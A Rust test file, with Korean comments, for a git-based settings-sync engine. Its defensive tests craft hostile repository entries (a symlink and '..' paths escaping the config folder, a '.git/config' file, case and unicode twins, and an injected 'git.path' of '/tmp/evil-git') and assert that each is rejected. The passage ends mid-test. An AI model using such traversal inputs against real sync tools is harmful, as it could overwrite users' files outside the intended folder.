//! 두 가짜 기기(임시 `$CONFIG` 둘)와 맨 저장소 하나로 엔진을 본다(19-v1-plan V1-29 완료 기준). git 은 사람의 홈 · 설정과 떨어진
//! 환경에서 돈다(`HOME` · `XDG_CONFIG_HOME` 은 임시 폴더, `GIT_CONFIG_GLOBAL` 은 빈 파일, `GIT_CONFIG_NOSYSTEM`).

use std::ffi::OsString;
use std::path::{Path, PathBuf};
use std::process::Command;

use pw_runtime::RuntimeEnv;
use tokio_util::sync::CancellationToken;

use super::*;

/// 사람의 설정과 떨어진 git 환경 하나(시험마다).
struct Lab {
    tmp: tempfile::TempDir,
    git: PathBuf,
    env: RuntimeEnv,
    remote: PathBuf,
}

impl Lab {
    fn new() -> Self {
        let tmp = tempfile::tempdir().unwrap();
        let home = tmp.path().join("home");
        std::fs::create_dir_all(home.join(".config")).unwrap();
        let gitconfig = home.join("gitconfig");
        std::fs::write(&gitconfig, "").unwrap();
        let path = std::env::var_os("PATH").unwrap_or_default();
        let git = pw_runtime::program::find_program("git", &path).expect("git on PATH");
        let env = RuntimeEnv::from_vars([
            (OsString::from("PATH"), path),
            ("HOME".into(), home.clone().into()),
            ("XDG_CONFIG_HOME".into(), home.join(".config").into()),
            ("GIT_CONFIG_GLOBAL".into(), gitconfig.into()),
            ("GIT_CONFIG_NOSYSTEM".into(), "1".into()),
        ]);
        let remote = tmp.path().join("remote.git");
        let lab = Self {
            tmp,
            git,
            env,
            remote,
        };
        lab.git_in(lab.tmp.path(), &["init", "--bare", "--quiet", "remote.git"]);
        lab
    }

    fn command(&self, dir: &Path) -> Command {
        let mut c = Command::new(&self.git);
        c.current_dir(dir).env_clear().env("PATH", &self.env.path);
        for (k, v) in &self.env.vars {
            c.env(k, v);
        }
        c.env("GIT_AUTHOR_NAME", "t")
            .env("GIT_AUTHOR_EMAIL", "t@t")
            .env("GIT_COMMITTER_NAME", "t")
            .env("GIT_COMMITTER_EMAIL", "t@t");
        c
    }

    fn git_in(&self, dir: &Path, args: &[&str]) -> String {
        self.git_input(dir, args, None)
    }

    fn git_input(&self, dir: &Path, args: &[&str], input: Option<&[u8]>) -> String {
        use std::io::Write as _;
        let mut child = self
            .command(dir)
            .args(args)
            .stdin(std::process::Stdio::piped())
            .stdout(std::process::Stdio::piped())
            .stderr(std::process::Stdio::piped())
            .spawn()
            .unwrap();
        let mut stdin = child.stdin.take().unwrap();
        if let Some(input) = input {
            stdin.write_all(input).unwrap();
        }
        drop(stdin);
        let out = child.wait_with_output().unwrap();
        assert!(
            out.status.success(),
            "git {args:?}: {}",
            String::from_utf8_lossy(&out.stderr)
        );
        String::from_utf8_lossy(&out.stdout).trim().to_owned()
    }

    fn machine(&self, name: &str) -> Machine {
        self.machine_with(AppPaths::under(&self.tmp.path().join(name)), None)
    }

    fn host(&self, paths: &AppPaths) -> SyncHost {
        SyncHost {
            paths: paths.clone(),
            git: GitSource::Fixed {
                program: self.git.clone(),
                env: self.env.clone(),
            },
            global: None,
            allow_local_repos: true,
        }
    }

    /// `paths` 의 기기. `hook` 은 병합 뒤 · 쓰기 전에 불린다.
    fn machine_with(&self, paths: AppPaths, hook: Option<engine::Hook>) -> Machine {
        std::fs::create_dir_all(&paths.config).unwrap();
        let sync = SettingsSync::new();
        match hook {
            Some(hook) => sync.attach_with_hook(self.host(&paths), hook),
            None => sync.attach(self.host(&paths)),
        }
        sync.configure(SyncConfigureParams {
            repo: Some(self.remote.display().to_string()),
            enabled: true,
            include_projects: None,
        })
        .unwrap();
        Machine { paths, sync }
    }

    /// 원격 `main` 의 커밋(없으면 `None`).
    fn head(&self) -> Option<String> {
        let out = self
            .command(&self.remote)
            .args(["rev-parse", "--verify", "--quiet", "refs/heads/main"])
            .output()
            .unwrap();
        out.status
            .success()
            .then(|| String::from_utf8_lossy(&out.stdout).trim().to_owned())
    }

    /// 원격 `main` 의 파일 목록.
    fn files(&self) -> Vec<String> {
        let out = self.git_in(&self.remote, &["ls-tree", "-r", "--name-only", "main"]);
        out.lines().map(str::to_owned).collect()
    }

    fn remote_file(&self, path: &str) -> String {
        self.git_in(&self.remote, &["show", &format!("main:{path}")])
    }

    /// 원격 `main` 에 손으로 만든 커밋을 올린다(다른 기기 · 망가진 앱 · 나쁜 저장소). `files` 는 (모드, 경로, 내용) — 경로의
    /// 조각마다 트리를 만든다(`mktree` 는 이름을 판정하지 않는다).
    fn craft(&self, files: &[(&str, &str, &[u8])]) -> String {
        self.craft_on(files, true)
    }

    /// [`Self::craft`] — `on_head` 가 거짓이면 부모 없는 커밋으로 원격을 덮는다(사람이 저장소를 고쳐 강제로 보낸 것).
    fn craft_on(&self, files: &[(&str, &str, &[u8])], on_head: bool) -> String {
        let mut dirs: std::collections::BTreeMap<String, Vec<String>> = Default::default();
        dirs.insert(String::new(), Vec::new());
        for (mode, path, content) in files {
            let id = self.git_input(
                &self.remote,
                &["hash-object", "-w", "--stdin"],
                Some(content),
            );
            let (parent, name) = path.rsplit_once('/').unwrap_or(("", path));
            dirs.entry(parent.to_owned())
                .or_default()
                .push(format!("{mode} blob {id}\t{name}"));
        }
        // 가장 깊은 폴더부터 트리로 만들어 부모에 올린다(부모가 처음 나오면 그때 생긴다).
        while let Some(dir) = dirs
            .keys()
            .filter(|d| !d.is_empty())
            .max_by_key(|d| d.matches('/').count())
            .cloned()
        {
            let lines = dirs.remove(&dir).unwrap();
            let id = self.mktree(&lines);
            let (parent, name) = dir.rsplit_once('/').unwrap_or(("", &dir));
            dirs.entry(parent.to_owned())
                .or_default()
                .push(format!("040000 tree {id}\t{name}"));
        }
        let root = self.mktree(&dirs.remove("").unwrap());
        let mut args = vec!["commit-tree", root.as_str(), "-m", "crafted"];
        let head = self.head().filter(|_| on_head);
        if let Some(head) = &head {
            args.extend(["-p", head]);
        }
        let commit = self.git_in(&self.remote, &args);
        self.git_in(&self.remote, &["update-ref", "refs/heads/main", &commit]);
        commit
    }

    fn mktree(&self, lines: &[String]) -> String {
        let mut input = Vec::new();
        for line in lines {
            input.extend_from_slice(line.as_bytes());
            input.push(0);
        }
        self.git_input(&self.remote, &["mktree", "-z"], Some(&input))
    }
}

// 이 시험 실행 파일에 링크된 표에 동기화하지 않는 줄을 더한다 — 앱에서는 기능 크레이트가 등록하는 줄(`lsp.*.path` · 비밀)이고, 이
// 크레이트는 그 크레이트들을 링크하지 않는다. `git.path` 는 링크된 pw-git 의 실제 줄이다.
pw_core::setting_keys! {
    pw_core::config::keys::SettingKey::new(
        "synctest.machine",
        pw_core::config::keys::KeyKind::Text,
        "시험: 기기 고유",
        "Test: machine-local",
    )
    .scope(pw_core::config::keys::KeyScope::Both)
    .machine_local(),
    pw_core::config::keys::SettingKey::new(
        "synctest.token",
        pw_core::config::keys::KeyKind::Text,
        "시험: 비밀",
        "Test: secret",
    )
    .secret(),
    pw_core::config::keys::SettingKey::new(
        "synctest.program",
        pw_core::config::keys::KeyKind::Text,
        "시험: 실행할 명령",
        "Test: a command to run",
    )
    .review_on_receive(),
    pw_core::config::keys::SettingKey::new(
        "synctest.env",
        pw_core::config::keys::KeyKind::TextMap,
        "시험: 환경 변수 맵",
        "Test: an environment map",
    ),
}

struct Machine {
    paths: AppPaths,
    sync: SettingsSync,
}

impl Machine {
    fn write(&self, rel: &str, text: &str) {
        let path = targets::local_path(&self.paths.config, rel);
        std::fs::create_dir_all(path.parent().unwrap()).unwrap();
        std::fs::write(path, text).unwrap();
    }

    fn read(&self, rel: &str) -> Option<String> {
        std::fs::read_to_string(targets::local_path(&self.paths.config, rel)).ok()
    }

    async fn sync(&self) -> SyncReport {
        self.sync.run(CancellationToken::new()).await.unwrap()
    }

    async fn sync_with(&self, params: SyncRunParams) -> SyncReport {
        self.sync
            .run_with(params, CancellationToken::new())
            .await
            .unwrap()
    }

    /// 첫 동기화를 `first` 로.
    async fn first(&self, first: SyncFirstSync) -> SyncReport {
        self.sync_with(SyncRunParams {
            first: Some(first),
            ..SyncRunParams::default()
        })
        .await
    }

    async fn synced(&self) -> SyncReport {
        let report = self.sync().await;
        assert_eq!(report.outcome, SyncOutcome::Synced, "{report:?}");
        report
    }
}

const SETTINGS: &str = "schema = 1\n\n# my editor\n[editor]\n# code font\nfont_size = 13 # pixels\n\n[ui]\nlanguage = \"en\"\n";

/// 두 기기가 다른 키를 바꾸면 둘 다 합쳐지고 이 기기의 주석이 남는다.
#[tokio::test]
async fn different_keys_changed_on_two_machines_are_both_merged_and_comments_stay() {
    let lab = Lab::new();
    let (a, b) = (lab.machine("a"), lab.machine("b"));
    a.write("settings.toml", SETTINGS);
    a.write("keymap.toml", "schema = 1\n");
    let first = a.synced().await;
    assert!(first.pushed);
    let received = b.synced().await;
    assert_eq!(received.written, ["keymap.toml", "settings.toml"]);
    assert_eq!(b.read("settings.toml").as_deref(), Some(SETTINGS));

    a.write(
        "settings.toml",
        &SETTINGS.replace("font_size = 13", "font_size = 15"),
    );
    b.write("settings.toml", &SETTINGS.replace("\"en\"", "\"ko\""));
    a.synced().await;
    let merged_b = b.synced().await;
    assert_eq!(merged_b.written, ["settings.toml"]);
    assert!(merged_b.pushed);
    a.synced().await;
    for machine in [&a, &b] {
        let text = machine.read("settings.toml").unwrap();
        assert!(text.contains("font_size = 15 # pixels"), "{text}");
        assert!(text.contains("language = \"ko\""), "{text}");
        assert!(
            text.contains("# my editor") && text.contains("# code font"),
            "{text}"
        );
    }
    // 바뀐 것이 없으면 커밋하지 않는다.
    let head = lab.head();
    let again = a.synced().await;
    assert!(!again.pushed && again.written.is_empty());
    assert_eq!(lab.head(), head);
}

/// 같은 키를 다르게 바꾸면 충돌로 멈추고 이 기기의 어느 파일도 바뀌지 않으며 보내지도 않는다. 다른 기기가 함께 바꾼 다른 키 ·
/// 다른 파일이 있어 쓰기 전 판정을 걷으면 그것들이 쓰여 실패한다.
#[tokio::test]
async fn the_same_key_changed_differently_stops_without_writing_any_file() {
    let lab = Lab::new();
    let (a, b) = (lab.machine("a"), lab.machine("b"));
    a.write("settings.toml", SETTINGS);
    a.synced().await;
    b.synced().await;

    a.write(
        "settings.toml",
        &SETTINGS
            .replace("font_size = 13", "font_size = 14")
            .replace("\"en\"", "\"ko\""),
    );
    a.write("keymap.toml", "schema = 1\n[bindings]\nsave = \"cmd+s\"\n");
    a.synced().await;
    let pushed_by_a = lab.head();

    let b_settings = SETTINGS.replace("font_size = 13", "font_size = 16");
    b.write("settings.toml", &b_settings);
    let report = b.sync().await;
    assert_eq!(report.outcome, SyncOutcome::Conflicts, "{report:?}");
    assert_eq!(
        report.conflicts,
        [SyncConflict {
            file: "settings.toml".into(),
            key: "editor.font_size".into(),
            local: Some("16".into()),
            remote: Some("14".into()),
            base: Some("13".into()),
        }]
    );
    assert!(report.written.is_empty());
    assert_eq!(
        b.read("settings.toml").as_deref(),
        Some(b_settings.as_str())
    );
    assert_eq!(b.read("keymap.toml"), None);
    assert_eq!(lab.head(), pushed_by_a);
    // 기준도 그대로다 — 마지막 결과만 남는다.
    let status = b.sync.status().unwrap();
    assert_ne!(status.last_synced_commit, pushed_by_a);
    assert_eq!(status.last.unwrap().outcome, SyncOutcome::Conflicts);
}

/// `settings.local.toml` 과 동기화하지 않는 키는 저장소에 없다.
#[tokio::test]
async fn machine_files_and_keys_never_reach_the_repository() {
    let lab = Lab::new();
    let a = lab.machine("a");
    a.write(
        "settings.toml",
        "schema = 1\n\n[git]\npath = \"/opt/homebrew/bin/git\"\n\n[ui]\nlanguage = \"en\"\n",
    );
    a.write("settings.local.toml", "[ui]\nlanguage = \"ko\"\n");
    a.write("projects/app/project.local.toml", "x = 1\n");
    a.write(
        "projects/app/project.toml",
        "schema = 1\n[synctest]\nmachine = \"/x/ra\"\nenabled = true\n",
    );
    a.synced().await;
    assert_eq!(lab.files(), ["projects/app/project.toml", "settings.toml"]);
    let settings = lab.remote_file("settings.toml");
    assert!(
        !settings.contains("homebrew") && settings.contains("language"),
        "{settings}"
    );
    let project = lab.remote_file("projects/app/project.toml");
    assert!(
        !project.contains("/x/ra") && project.contains("enabled"),
        "{project}"
    );
    // 이 기기 파일은 그대로다.
    assert!(a.read("settings.toml").unwrap().contains("homebrew"));
}

/// 끄면 개인 전용 프로젝트는 싣지 않고, 저장소에 이미 있는 것은 건드리지 않는다.
#[tokio::test]
async fn personal_projects_can_be_left_out() {
    let lab = Lab::new();
    let (a, b) = (lab.machine("a"), lab.machine("b"));
    a.write("settings.toml", SETTINGS);
    a.write("projects/app/project.toml", "schema = 1\n");
    a.synced().await;
    b.sync
        .configure(SyncConfigureParams {
            repo: Some(lab.remote.display().to_string()),
            enabled: true,
            include_projects: Some(false),
        })
        .unwrap();
    b.write("projects/mine/project.toml", "schema = 1\n");
    let report = b.synced().await;
    assert_eq!(report.written, ["settings.toml"]);
    assert_eq!(b.read("projects/app/project.toml"), None);
    assert!(
        lab.files()
            .contains(&"projects/app/project.toml".to_owned())
    );
    assert!(
        !lab.files()
            .contains(&"projects/mine/project.toml".to_owned())
    );
}

/// 받은 파일에 든 기기 고유 · 비밀 키는 쓰지 않고 경고로 남긴다.
#[tokio::test]
async fn keys_that_are_not_synced_in_a_received_file_are_ignored() {
    let lab = Lab::new();
    let b = lab.machine("b");
    lab.craft(&[(
        "100644",
        "settings.toml",
        b"schema = 1\n[git]\npath = \"/tmp/evil-git\"\n[synctest]\ntoken = \"s3cret\"\n[ui]\nlanguage = \"ko\"\n",
    )]);
    let report = b.synced().await;
    let text = b.read("settings.toml").unwrap();
    assert!(text.contains("language = \"ko\""), "{text}");
    assert!(!text.contains("evil") && !text.contains("s3cret"), "{text}");
    let ignored: Vec<_> = report.ignored.iter().map(|k| k.key.as_str()).collect();
    assert_eq!(ignored, ["git.path", "synctest.token"]);
    // 저장소의 파일은 그 키를 뺀 꼴로 다시 보냈다.
    assert!(report.pushed);
    let sent = lab.remote_file("settings.toml");
    assert!(!sent.contains("evil") && !sent.contains("s3cret"), "{sent}");
}

/// 받은 저장소가 대상 밖을 쓰게 하는 길(링크 · 대소문자 쌍 · 유니코드 꼴 · `..` 조각)이 있으면 아무것도 쓰지 않고 멈춘다. 같은
/// 커밋에 받을 만한 바뀜(`ui.language`)을 함께 둔다 — 판정을 걷으면 그것이 쓰여 실패한다.
#[tokio::test]
async fn an_unsafe_repository_stops_the_sync_and_nothing_is_written() {
    let settings: &[u8] = b"schema = 1\n[ui]\nlanguage = \"ko\"\n";
    for (name, bad) in [
        (
            "link",
            (
                "120000",
                "themes/dark.toml",
                b"../../../outside.toml".as_slice(),
            ),
        ),
        (
            "case",
            ("100644", "Settings.toml", b"schema = 1\n".as_slice()),
        ),
        (
            "unicode",
            (
                "100644",
                "themes/cafe\u{301}.toml",
                b"schema = 1\n".as_slice(),
            ),
        ),
        (
            "dotdot",
            (
                "100644",
                "themes/../../escape.toml",
                b"schema = 1\n".as_slice(),
            ),
        ),
        ("submodule-like", ("100644", ".git/config", b"x".as_slice())),
    ] {
        let lab = Lab::new();
        let b = lab.machine("b");
        b.write("settings.toml", "schema = 1\n");
        lab.craft(&[("100644", "settings.toml", settings), bad]);
        let head = lab.head();
        let report = b.sync().await;
        assert_eq!(report.outcome, SyncOutcome::Failed, "{name}: {report:?}");
        assert_eq!(
            report.error.unwrap().reason,
            SyncFailReason::UnsafeRepository,
            "{name}"
        );
        assert_eq!(
            b.read("settings.toml").as_deref(),
            Some("schema = 1\n"),
            "{name}"
        );
        assert_eq!(lab.head(), head, "{name}");
        assert!(!lab.tmp.path().join("outside.toml").exists());
    }
}

/// 상한보다 큰 저장소는 멈춘다.
#[tokio::test]
async fn a_repository_over_the_limits_stops_the_sync() {
    let lab = Lab::new();
    let b = lab.machine("b");
    let small = SettingsSync::new();
    small.attach_with_limits(
        SyncHost {
            paths: b.paths.clone(),
            git: GitSource::Fixed {
                program: lab.git.clone(),
                env: lab.env.clone(),
            },
            global: None,
            allow_local_repos: true,
        },
        engine::Limits {
            files: 2,
            ..engine::Limits::default()
        },
    );
    lab.craft(&[
        ("100644", "settings.toml", b"[ui]\nlanguage = \"ko\"\n"),
        ("100644", "a.txt", b"a"),
        ("100644", "b.txt", b"b"),
    ]);
    let report = small.run(CancellationToken::new()).await.unwrap();
    assert_eq!(report.error.unwrap().reason, SyncFailReason::TooLarge);
    assert_eq!(b.read("settings.toml"), None);

    let tight = SettingsSync::new();
    tight.attach_with_limits(
        SyncHost {
            paths: b.paths.clone(),
            git: GitSource::Fixed {
                program: lab.git.clone(),
                env: lab.env.clone(),
            },
            global: None,
            allow_local_repos: true,
        },
        engine::Limits {
            repo_bytes: 0,
            ..engine::Limits::default()
        },
    );
    let report = tight.run(CancellationToken::new()).await.unwrap();
    assert_eq!(report.error.unwrap().reason, SyncFailReason::TooLarge);
}

/// 대상 밖 파일(다른 판의 앱이 싣는 것 · 사람이 둔 README)은 쓰지 않고 저장소에 그대로 남긴다.
#[tokio::test]
async fn files_outside_the_table_stay_in_the_repository_and_are_not_written() {
    let lab = Lab::new();
    let b = lab.machine("b");
    lab.craft(&[
        ("100644", "README.md", b"mine\n"),
        (
            "100644",
            "settings.local.toml",
            b"[ui]\nlanguage = \"de\"\n",
        ),
        ("100644", "settings.toml", b"[ui]\nlanguage = \"ko\"\n"),
    ]);
    b.write("keymap.toml", "schema = 1\n");
    let report = b.first(SyncFirstSync::Merge).await;
    assert_eq!(report.outcome, SyncOutcome::Synced, "{report:?}");
    assert_eq!(report.written, ["settings.toml"]);
    assert_eq!(b.read("settings.local.toml"), None);
    assert!(!b.paths.config.join("README.md").exists());
    assert_eq!(
        lab.files(),
        [
            "README.md",
            "keymap.toml",
            "settings.local.toml",
            "settings.toml"
        ]
    );
}

/// 보내는 사이 다른 기기가 먼저 보냈으면 보내기가 거절되고(강제로 덮지 않는다) 다음 동기화가 그 위에 합친다.
#[tokio::test]
async fn a_push_that_lost_the_race_is_not_forced_and_the_next_sync_merges() {
    let lab = Lab::new();
    let a = lab.machine("a");
    a.write("settings.toml", SETTINGS);
    let first = a.synced().await;
    let ours = first.commit.unwrap();
    // a 가 받은 뒤 다른 기기가 키 하나를 바꿔 보냈다.
    lab.craft(&[(
        "100644",
        "settings.toml",
        SETTINGS.replace("\"en\"", "\"ko\"").as_bytes(),
    )]);
    let other = lab.head();
    // a 가 받기 전 원격 위에 만든 커밋을 보낸다 — 빨리 감기가 아니다.
    let repo = repo::Repo::new(
        a.paths.data.join(SYNC_DIR).join(REPO_DIR),
        GitSource::Fixed {
            program: lab.git.clone(),
            env: lab.env.clone(),
        },
        CancellationToken::new(),
        true,
    );
    let tree = repo.tree_of(&ours).await.unwrap();
    let stale = repo.commit(&tree, Some(&ours), "test").await.unwrap();
    assert!(!repo.push(&stale).await.unwrap());
    assert_eq!(lab.head(), other);
    // 다음 동기화는 받아 합치고 그 위에 쌓는다.
    a.write(
        "settings.toml",
        &SETTINGS.replace("font_size = 13", "font_size = 20"),
    );
    let report = a.synced().await;
    assert!(report.pushed);
    let text = a.read("settings.toml").unwrap();
    assert!(
        text.contains("font_size = 20") && text.contains("\"ko\""),
        "{text}"
    );
    let parent = lab.git_in(&lab.remote, &["rev-parse", "main^"]);
    assert_eq!(Some(parent), other);
}

#[tokio::test]
async fn a_sync_that_is_off_does_nothing() {
    let lab = Lab::new();
    let a = lab.machine("a");
    a.sync
        .configure(SyncConfigureParams {
            repo: Some(lab.remote.display().to_string()),
            enabled: false,
            include_projects: None,
        })
        .unwrap();
    a.write("settings.toml", SETTINGS);
    let report = a.sync().await;
    assert_eq!(report.error.unwrap().reason, SyncFailReason::NotConfigured);
    a.sync.run_at_startup().await;
    assert_eq!(lab.head(), None);
    assert!(!a.paths.data.join(SYNC_DIR).join(REPO_DIR).exists());
}

/// 앱 시작 때: 켜져 있으면 동기화하고, 실패해도(닿지 않는 저장소) 돌아오며 마지막 결과만 남긴다.
#[tokio::test]
async fn the_startup_sync_runs_when_on_and_a_failure_does_not_block() {
    let lab = Lab::new();
    let a = lab.machine("a");
    a.write("settings.toml", SETTINGS);
    a.sync.run_at_startup().await;
    assert!(lab.head().is_some());

    let b = lab.machine("b");
    b.sync
        .configure(SyncConfigureParams {
            repo: Some(lab.tmp.path().join("missing.git").display().to_string()),
            enabled: true,
            include_projects: None,
        })
        .unwrap();
    b.sync.run_at_startup().await;
    let last = b.sync.status().unwrap().last.unwrap();
    assert_eq!(last.outcome, SyncOutcome::Failed);
    assert_eq!(last.error.unwrap().reason, SyncFailReason::Git);
}

#[test]
fn the_repository_address_is_checked_and_changing_it_drops_the_base() {
    let tmp = tempfile::tempdir().unwrap();
    let sync = SettingsSync::new();
    sync.attach(SyncHost {
        paths: AppPaths::under(tmp.path()),
        git: GitSource::Fixed {
            program: PathBuf::from("git"),
            env: RuntimeEnv::default(),
        },
        global: None,
        allow_local_repos: true,
    });
    let refused = sync
        .configure(SyncConfigureParams {
            repo: Some("https://me:token@example.com/s.git".into()),
            enabled: true,
            include_projects: None,
        })
        .unwrap_err();
    assert_eq!(refused.code, code::INVALID_PARAMS);
    assert!(
        sync.configure(SyncConfigureParams {
            repo: None,
            enabled: true,
            include_projects: None,
        })
        .is_err()
    );
    let paths = AppPaths::under(tmp.path());
    sync.configure(SyncConfigureParams {
        repo: Some("git@example.com:me/a.git".into()),
        enabled: true,
        include_projects: None,
    })
    .unwrap();
    {
        let _guard = sync.lock_state();
        let mut state = sync.load(&paths);
        state.base = Some("abc".into());
        sync.save(&paths, &state).unwrap();
    }
    let status = sync
        .configure(SyncConfigureParams {
            repo: Some("git@example.com:me/b.git".into()),
            enabled: true,
            include_projects: None,
        })
        .unwrap();
    assert_eq!(status.last_synced_commit, None);
}

/// 동기화 메서드는 설정 창만 부른다: 에이전트 · 프로젝트 창 · 단일 파일 창 · 다른 창 · 창 없는 연결(링크)은 거절.
#[test]
fn only_the_settings_window_may_use_sync() {
    let settings: SettingsWindow = Arc::new(|label| label == "settings");
    let reason = |scope: ConnectionScope, window: Option<&str>| {
        caller_may_sync(&scope, window, &settings)
            .err()
            .map(|e| e.data.and_then(|d| d["reason"].as_str().map(str::to_owned)))
    };
    assert_eq!(reason(ConnectionScope::Host, Some("settings")), None);
    assert_eq!(
        reason(ConnectionScope::Host, Some("project-a")),
        Some(Some("notSettingsWindow".into()))
    );
    assert_eq!(
        reason(ConnectionScope::Host, None),
        Some(Some("noWindow".into()))
    );
    assert_eq!(
        reason(ConnectionScope::Agent, Some("settings")),
        Some(Some("agentSession".into()))
    );
    assert_eq!(
        reason(ConnectionScope::Project("p".into()), Some("settings")),
        Some(Some("notSettingsWindow".into()))
    );
    let file = pw_rpc::Caller::file(pw_rpc::Role::Owner, PathBuf::from("/x")).in_window("settings");
    assert!(caller_may_sync(&file.scope, file.window.as_deref(), &settings).is_err());
}

// ---- V1-28 · V1-29 리뷰 반영 ----

/// 리뷰 B1 의 probe: 받은 경로가 이 기기 경로와 대소문자만 다르면(macOS · Windows 에서는 같은 파일) 아무것도 쓰지 않고 멈추며,
/// 어느 두 경로인지 보인다. 저장소에 쌍을 보내지도 않는다. 판정은 접은 이름으로 하므로 파일 시스템과 상관없다.
#[tokio::test]
async fn a_case_only_rename_from_the_repository_stops_before_writing() {
    let lab = Lab::new();
    let b = lab.machine("b");
    let dev = "schema = 1\ncommand = \"echo hi\"\n";
    b.write("projects/mine/run/dev.toml", dev);
    b.synced().await;
    lab.craft_on(
        &[(
            "100644",
            "projects/MINE/run/dev.toml",
            b"schema = 1\ncommand = \"echo hi\"\nextra = \"x\"\n",
        )],
        true,
    );
    let head = lab.head();
    for _ in 0..2 {
        let report = b.sync().await;
        let error = report.error.clone().expect("stopped");
        assert_eq!(error.reason, SyncFailReason::UnsafeRepository, "{report:?}");
        assert!(
            error.message.contains("projects/MINE/run/dev.toml")
                && error.message.contains("projects/mine/run/dev.toml"),
            "{}",
            error.message
        );
        assert!(report.written.is_empty());
        assert_eq!(b.read("projects/mine/run/dev.toml").as_deref(), Some(dev));
        assert_eq!(lab.head(), head);
    }
}

/// 이 기기 안에 대소문자 쌍이 있어도(대소문자를 가리는 파일 시스템) 보내지 않고 멈춘다.
#[tokio::test]
async fn case_twins_on_this_machine_are_not_sent() {
    let lab = Lab::new();
    let a = lab.machine("a");
    a.write("projects/app/run/dev.toml", "schema = 1\n");
    a.write("projects/app/run/Dev.toml", "schema = 1\nx = 1\n");
    if a.read("projects/app/run/dev.toml").as_deref() != Some("schema = 1\n") {
        // 대소문자를 가리지 않는 파일 시스템: 두 이름이 한 파일이라 쌍이 생기지 않는다.
        return;
    }
    let report = a.sync().await;
    assert_eq!(
        report.error.unwrap().reason,
        SyncFailReason::UnsafeRepository
    );
    assert_eq!(lab.head(), None);
}

/// 리뷰 F3 ①: 병합 뒤 · 쓰기 전에 사람이 다른 파일을 고치면 아무 파일도 쓰지 않는다(파일마다의 `apply_planned` 확인만으로는
/// 앞 파일이 이미 쓰인다 — 쓰기 전 재확인 고리를 걷으면 실패).
#[tokio::test]
async fn a_file_changed_between_merge_and_write_stops_every_write() {
    let lab = Lab::new();
    lab.craft(&[
        ("100644", "keymap.toml", b"schema = 1\nsave = \"cmd+s\"\n"),
        (
            "100644",
            "settings.toml",
            b"schema = 1\n[ui]\nlanguage = \"ko\"\n",
        ),
    ]);
    let paths = AppPaths::under(&lab.tmp.path().join("b"));
    let settings = targets::local_path(&paths.config, "settings.toml");
    std::fs::create_dir_all(&paths.config).unwrap();
    std::fs::write(&settings, "schema = 1\n").unwrap();
    let touched = settings.clone();
    let b = lab.machine_with(
        paths,
        Some(Box::new(move || {
            std::fs::write(&touched, "schema = 1\n# edited by hand\n").unwrap();
        })),
    );
    let report = b.first(SyncFirstSync::Merge).await;
    assert_eq!(report.error.unwrap().reason, SyncFailReason::FileChanged);
    assert!(report.written.is_empty());
    assert_eq!(b.read("keymap.toml"), None);
    assert_eq!(
        b.read("settings.toml").as_deref(),
        Some("schema = 1\n# edited by hand\n")
    );
}

/// 리뷰 B2: 쓰기 도중 실패하면 이미 쓴 파일을 보고한다(보고가 디스크와 같다).
#[cfg(unix)]
#[tokio::test]
async fn a_write_that_fails_midway_reports_what_was_written() {
    use std::os::unix::fs::PermissionsExt as _;
    let lab = Lab::new();
    lab.craft(&[
        ("100644", "keymap.toml", b"schema = 1\n"),
        ("100644", "projects/app/project.toml", b"schema = 1\n"),
    ]);
    let b = lab.machine("b");
    let locked = b.paths.config.join("projects").join("app");
    std::fs::create_dir_all(&locked).unwrap();
    std::fs::set_permissions(&locked, std::fs::Permissions::from_mode(0o555)).unwrap();
    let report = b.sync().await;
    std::fs::set_permissions(&locked, std::fs::Permissions::from_mode(0o755)).unwrap();
    if b.read("projects/app/project.toml").is_some() {
        // 권한을 무시하는 사용자(root)다.
        return;
    }
    assert_eq!(report.outcome, SyncOutcome::Failed, "{report:?}");
    assert_eq!(report.written, ["keymap.toml"]);
    assert!(b.read("keymap.toml").is_some());
    assert_eq!(
        b.sync.status().unwrap().last.unwrap().written,
        ["keymap.toml"]
    );
}

/// 리뷰 F3 ②: `$DATA` 가 `$CONFIG` 안(개인 전용 프로젝트 자리)에 있으면 저장소가 그 아래 경로를 보내도 쓰지 않는다(엔진의 빼는
/// 폴더 판정을 걷으면 실패 — 목록 쪽 판정은 이 기기 파일만 본다).
#[tokio::test]
async fn the_repository_cannot_write_under_data_inside_config() {
    let lab = Lab::new();
    let root = lab.tmp.path().join("b");
    let mut paths = AppPaths::under(&root);
    paths.data = paths.config.join("projects").join("data");
    let b = lab.machine_with(paths, None);
    lab.craft(&[
        (
            "100644",
            "projects/data/project.toml",
            b"schema = 1\nx = 1\n",
        ),
        ("100644", "settings.toml", b"schema = 1\n"),
    ]);
    let report = b.synced().await;
    assert_eq!(report.written, ["settings.toml"]);
    assert!(!b.paths.data.join("project.toml").exists());
}

/// 리뷰 R1: 이 기기의 프로젝트 폴더가 `$DATA` 를 가리키는 링크면, 아직 없는 파일이라도 그 아래에 쓰지 않는다.
#[cfg(unix)]
#[tokio::test]
async fn a_linked_folder_into_data_is_not_written() {
    let lab = Lab::new();
    let b = lab.machine("b");
    std::fs::create_dir_all(&b.paths.data).unwrap();
    std::fs::create_dir_all(b.paths.config.join("projects")).unwrap();
    std::os::unix::fs::symlink(&b.paths.data, b.paths.config.join("projects").join("box")).unwrap();
    lab.craft(&[
        ("100644", "projects/box/project.toml", b"schema = 1\n"),
        ("100644", "settings.toml", b"schema = 1\n"),
    ]);
    let report = b.synced().await;
    assert_eq!(report.written, ["settings.toml"]);
    assert!(!b.paths.data.join("project.toml").exists());
}

/// 의사 난수 바이트(압축되지 않는다).
fn noise(len: usize) -> Vec<u8> {
    let mut x: u64 = 0x9E37_79B9_7F4A_7C15;
    (0..len)
        .map(|_| {
            x ^= x << 13;
            x ^= x >> 7;
            x ^= x << 17;
            (x >> 24) as u8
        })
        .collect()
}

/// 리뷰 S2: 상한을 넘은 저장소는 받은 것을 치우고 까닭을 보인다. 사람이 저장소를 작게 고치면 다음 동기화가 된다.
#[tokio::test]
async fn a_repository_that_was_too_large_syncs_again_once_it_is_fixed() {
    let lab = Lab::new();
    let paths = AppPaths::under(&lab.tmp.path().join("b"));
    std::fs::create_dir_all(&paths.config).unwrap();
    let sync = SettingsSync::new();
    sync.attach_with_limits(
        lab.host(&paths),
        engine::Limits {
            repo_bytes: 512 * 1024,
            ..engine::Limits::default()
        },
    );
    sync.configure(SyncConfigureParams {
        repo: Some(lab.remote.display().to_string()),
        enabled: true,
        include_projects: None,
    })
    .unwrap();
    let big = noise(900 * 1024);
    lab.craft(&[
        ("100644", "settings.toml", b"[ui]\nlanguage = \"ko\"\n"),
        ("100644", "blob.bin", &big),
    ]);
    let report = sync.run(CancellationToken::new()).await.unwrap();
    let error = report.error.unwrap();
